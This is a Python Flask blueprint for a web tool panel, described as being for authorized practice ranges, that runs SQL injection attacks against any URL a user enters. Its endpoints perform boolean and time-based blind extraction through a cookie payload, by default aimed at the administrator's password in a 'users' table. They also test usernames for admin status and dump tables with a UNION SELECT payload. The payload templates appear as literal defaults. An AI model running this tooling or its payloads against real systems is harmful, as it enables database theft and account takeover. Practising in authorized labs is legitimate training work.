# -*- coding: utf-8 -*-
"""Flask blueprint for the ``布尔盲注提取`` Web tool panel."""

import secrets
import threading
import time
import uuid

from flask import Blueprint, Response, jsonify, render_template, request, session

from ruasecbox.modules.sqli.engine import BlindInjector
from ruasecbox.modules.sqli.names import check_names
from ruasecbox.web.registry import ToolMeta

TOOL_META = ToolMeta(
    slug="sqli",
    name="Cookie 盲注",
    category="授权靶场",
    summary="用于授权环境中的学习与复盘。网页结果默认遮挡，可手动清除当前会话记录。",
    endpoint="sqli_web.index",
    badge="V0.2",
)

bp = Blueprint("sqli_web", __name__, url_prefix="/tools/sqli")

_JOBS: dict[str, dict] = {}
_INJECTORS: dict[str, BlindInjector] = {}
_LOCK = threading.Lock()

_MAX_JOBS = 20


def _session_id() -> str:
    """Use an opaque owner ID, never task data, in the signed session cookie."""
    if "private_owner" not in session:
        session["private_owner"] = secrets.token_hex(16)
    return session["private_owner"]


def _prune() -> None:
    with _LOCK:
        if len(_JOBS) <= _MAX_JOBS:
            return
        finished = [
            (jid, job.get("finished_ts", 0))
            for jid, job in _JOBS.items()
            if job.get("status") != "running"
        ]
        finished.sort(key=lambda item: item[1])
        for jid, _ in finished[: len(_JOBS) - _MAX_JOBS]:
            _JOBS.pop(jid, None)
            _INJECTORS.pop(jid, None)


def _new_job(kind: str = "blind", total: int = 0) -> str:
    job_id = uuid.uuid4().hex[:12]
    owner = _session_id()
    with _LOCK:
        _JOBS[job_id] = {
            "_owner": owner,
            "id": job_id,
            "kind": kind,
            "status": "running",
            "stage": "starting",
            "length": 0,
            "pos": 0,
            "char": "",
            "password": "",
            "requests": 0,
            "errors": 0,
            "error": "",
            "total": total,
            "checked": 0,
            "current": "",
            "hits": [],
            "started_at": time.strftime("%H:%M:%S"),
            "finished_ts": 0.0,
        }
    _prune()
    return job_id


def _update(job_id: str, **kwargs) -> None:
    with _LOCK:
        job = _JOBS.get(job_id)
        if job is not None:
            job.update(kwargs)


def _finish(job_id: str, **kwargs) -> None:
    with _LOCK:
        job = _JOBS.get(job_id)
        if job is not None:
            job.update(kwargs)
            job["finished_ts"] = time.time()
        _INJECTORS.pop(job_id, None)


def _clamp_int(raw, default: int, low: int, high: int) -> int:
    try:
        value = int(raw)
    except (TypeError, ValueError):
        return default
    return max(low, min(high, value))


def _clamp_float(raw, default: float, low: float, high: float) -> float:
    try:
        value = float(raw)
    except (TypeError, ValueError):
        return default
    return max(low, min(high, value))


def _text(payload: dict, key: str, default: str = "") -> str:
    value = payload.get(key)
    return str(value).strip() if value is not None else default


@bp.get("/")
def index() -> str:
    _session_id()
    return render_template("sqli.html", active_tool="sqli")


@bp.post("/api/run")
def api_run() -> tuple[Response, int] | Response:
    payload = request.get_json(silent=True) or {}

    url = _text(payload, "url")
    cookie_template = _text(payload, "cookie_template")
    if not url or not url.lower().startswith(("http://", "https://")):
        return jsonify({"error": "请填写以 http:// 或 https:// 开头的目标 URL"}), 400
    if not cookie_template:
        return jsonify({"error": "请填写 Cookie 模板"}), 400
    if "{payload}" not in cookie_template:
        return jsonify({"error": "Cookie 模板里没有找到 {payload} 占位符"}), 400

    payload_template = _text(payload, "payload_template") or "' AND ({condition})--;"
    if "{condition}" not in payload_template:
        return jsonify({"error": "payload 模板里没有找到 {condition} 占位符"}), 400

    job_id = _new_job()

    injector = BlindInjector(
        url=url,
        cookie_template=cookie_template,
        success_flag=_text(payload, "success_flag") or "Welcome back",
        table=_text(payload, "table") or "users",
        column=_text(payload, "column") or "password",
        where_clause=_text(payload, "where_clause") or "username='administrator'",
        payload_template=_text(payload, "payload_template") or "' AND ({condition})--;",
        mode=_text(payload, "mode") or "boolean",
        sleep_seconds=_clamp_float(payload.get("sleep_seconds"), 2.0, 0.2, 30.0),
        time_threshold=_clamp_float(payload.get("time_threshold"), 0.6, 0.2, 1.5),
        max_length=_clamp_int(payload.get("max_length"), 80, 8, 512),
        char_min=_clamp_int(payload.get("char_min"), 32, 1, 126),
        char_max=_clamp_int(payload.get("char_max"), 126, 2, 126),
        delay=_clamp_float(payload.get("delay"), 0.0, 0.0, 10.0),
        timeout=_clamp_float(payload.get("timeout"), 10.0, 1.0, 120.0),
        retries=_clamp_int(payload.get("retries"), 2, 0, 10),
        proxy=_text(payload, "proxy"),
        verbose=False,
    )
    if injector.char_max <= injector.char_min:
        return jsonify({"error": "字符码上限必须大于下限"}), 400

    with _LOCK:
        _INJECTORS[job_id] = injector

    def _worker() -> None:
        def on_progress(stage: str, data: dict) -> None:
            if stage == "calibrate":
                _update(job_id, stage="calibrate", baseline=round(data["baseline"], 2))
            elif stage == "length":
                _update(job_id, stage="length", length=data["length"])
            elif stage == "char":
                _update(
                    job_id,
                    stage="char",
                    pos=data["pos"],
                    char=data["char"],
                    password=data["password"],
                )

        try:
            result = injector.run(on_progress=on_progress)
            _finish(
                job_id,
                status="done",
                stage="done",
                password=result["password"],
                length=result["length"],
                requests=result["requests"],
                errors=result["errors"],
            )
        except Exception as exc:  # noqa: BLE001 - 任务线程统一兜底
            _finish(job_id, status="error", stage="error", error=str(exc))

    threading.Thread(target=_worker, daemon=True).start()
    return jsonify({"job_id": job_id})


@bp.post("/api/check-names")
def api_check_names() -> tuple[Response, int] | Response:
    """名单判定：逐个问「他是不是管理员」。"""
    payload = request.get_json() or {}

    url = _text(payload, "url")
    cookie_template = _text(payload, "cookie_template")
    payload_template = _text(payload, "payload_template") or "' AND ({condition})--;"
    condition_template = _text(payload, "condition_template")
    names_text = payload.get("names_text") or ""

    if not url:
        return jsonify({"error": "缺少目标 URL"}), 400
    if "{payload}" not in cookie_template:
        return jsonify({"error": "Cookie 模板里没有找到 {payload} 占位符"}), 400
    if "{condition}" not in payload_template:
        return jsonify({"error": "payload 模板里没有找到 {condition} 占位符"}), 400
    if "{name}" not in condition_template:
        return jsonify({"error": "判定条件里没有找到 {name} 占位符"}), 400

    names = [line.strip() for line in names_text.splitlines() if line.strip()]
    if not names:
        return jsonify({"error": "名单为空"}), 400

    try:
        injector = BlindInjector(
            url=url,
            cookie_template=cookie_template,
            payload_template=payload_template,
            mode=_text(payload, "mode") or "boolean",
            success_flag=_text(payload, "success_flag") or "Welcome back",
            sleep_seconds=_clamp_float(payload.get("sleep_seconds"), 2.0, 0.2, 30.0),
            time_threshold=_clamp_float(payload.get("time_threshold"), 0.6, 0.2, 1.5),
            delay=_clamp_float(payload.get("delay"), 0.0, 0.0, 10.0),
            timeout=_clamp_float(payload.get("timeout"), 10.0, 1.0, 120.0),
            retries=_clamp_int(payload.get("retries"), 2, 0, 10),
            proxy=_text(payload, "proxy"),
            verbose=False,
        )
    except ValueError as exc:
        return jsonify({"error": str(exc)}), 400

    job_id = _new_job(kind="names", total=len(names))
    with _LOCK:
        _INJECTORS[job_id] = injector

    def worker() -> None:
        def on_progress(name: str, hit: bool) -> None:
            with _LOCK:
                job = _JOBS.get(job_id)
                if job is not None:
                    job["checked"] = job.get("checked", 0) + 1
                    job["current"] = name
                    if hit:
                        job.setdefault("hits", []).append(name)

        try:
            hits = check_names(injector, names_text, condition_template, on_progress)
            _finish(job_id, status="done", hits=hits, checked=len(names))
        except Exception as exc:  # noqa: BLE001
            _finish(job_id, status="error", error=str(exc))

    threading.Thread(target=worker, daemon=True).start()
    return jsonify({"job_id": job_id})


@bp.post("/api/extract-names")
def api_extract_names() -> tuple[Response, int] | Response:
    """从粘贴的响应 HTML 里提取候选用户名。

    ``column`` 为 0 时用宽松模式（抓所有文本）；大于 0 时只取表格每行的第 N 列。
    """
    payload = request.get_json() or {}
    html = payload.get("html") or ""
    try:
        column = int(payload.get("column") or 0)
    except (TypeError, ValueError):
        column = 0

    if not str(html).strip():
        return jsonify({"error": "响应内容为空"}), 400

    try:
        from bs4 import BeautifulSoup
    except ImportError:
        return jsonify({"error": "缺少 beautifulsoup4"}), 500

    try:
        soup = BeautifulSoup(str(html), "html.parser")
    except Exception as exc:  # noqa: BLE001
        return jsonify({"error": f"解析失败：{exc}"}), 400

    if column > 0:
        # 按表格列提取
        collected = []
        for tr in soup.find_all("tr"):
            cells = tr.find_all(["td", "th"])
            if len(cells) >= column:
                text = cells[column - 1].get_text(strip=True)
                if text:
                    collected.append(text)
    else:
        # 宽松模式：抓所有常见容器里的文本
        collected = []
        for tag in soup.find_all(["td", "a", "li", "span"]):
            text = tag.get_text(strip=True)
            if text:
                collected.append(text)

    seen = set()
    names = []
    for item in collected:
        if item in seen:
            continue
        seen.add(item)
        names.append(item)

    return jsonify({"names": names, "count": len(names)})


@bp.post("/api/union-dump")
def api_union_dump() -> tuple[Response, int] | Response:
    """UNION 拖库：一次请求把数据拉出来，标线索。"""
    from ruasecbox.modules.sqli.union import union_dump

    payload = request.get_json() or {}
    url_template = _text(payload, "url_template")
    if not url_template:
        return jsonify({"error": "缺少 URL 模板"}), 400
    if "{payload}" not in url_template:
        return jsonify({"error": "URL 模板里没有找到 {payload} 占位符"}), 400

    rows, error = union_dump(
        url_template=url_template,
        table=_text(payload, "table") or "users",
        fields=_text(payload, "fields") or "username,password",
        payload_template=_text(payload, "payload_template") or "' UNION SELECT {fields} FROM {table}--",
        timeout=_clamp_float(payload.get("timeout"), 10.0, 1.0, 120.0),
        proxy=_text(payload, "proxy"),
    )
    if error:
        return jsonify({"error": error}), 400

    return jsonify({"rows": rows, "count": len(rows)})


@bp.get("/api/progress/<job_id>")
def api_progress(job_id: str) -> tuple[Response, int] | Response:
    with _LOCK:
        job = _JOBS.get(job_id)
        if job is None or job["_owner"] != session.get("private_owner"):
            return jsonify({"error": "任务不存在或已过期"}), 404
        snapshot = {k: v for k, v in job.items() if k != "_owner"}
    return jsonify(snapshot)


@bp.post("/api/stop/<job_id>")
def api_stop(job_id: str) -> tuple[Response, int] | Response:
    with _LOCK:
        job = _JOBS.get(job_id)
        if job is None or job["_owner"] != session.get("private_owner"):
            return jsonify({"error": "任务不存在或已结束"}), 404
        injector = _INJECTORS.get(job_id)
    if injector is None:
        return jsonify({"error": "任务不存在或已结束"}), 404
    injector.stop()
    _update(job_id, status="stopping")
    return jsonify({"ok": True})


@bp.get("/api/history")
def api_history() -> Response:
    owner = session.get("private_owner")
    with _LOCK:
        items = [
            {
                "id": job["id"],
                "status": job["status"],
                "requests": job["requests"],
                "started_at": job["started_at"],
            }
            for job in _JOBS.values()
            if job["_owner"] == owner and job["status"] in ("done", "error")
        ]
    items.sort(key=lambda item: item["started_at"], reverse=True)
    return jsonify({"items": items[:10]})


@bp.post("/api/clear")
def api_clear() -> Response:
    """Forget this browser session's records, including partial results."""
    owner = session.get("private_owner")
    with _LOCK:
        ids = [jid for jid, job in _JOBS.items() if job["_owner"] == owner]
        for jid in ids:
            injector = _INJECTORS.pop(jid, None)
            if injector is not None:
                injector.stop()
            del _JOBS[jid]
    return jsonify({"cleared": len(ids)})
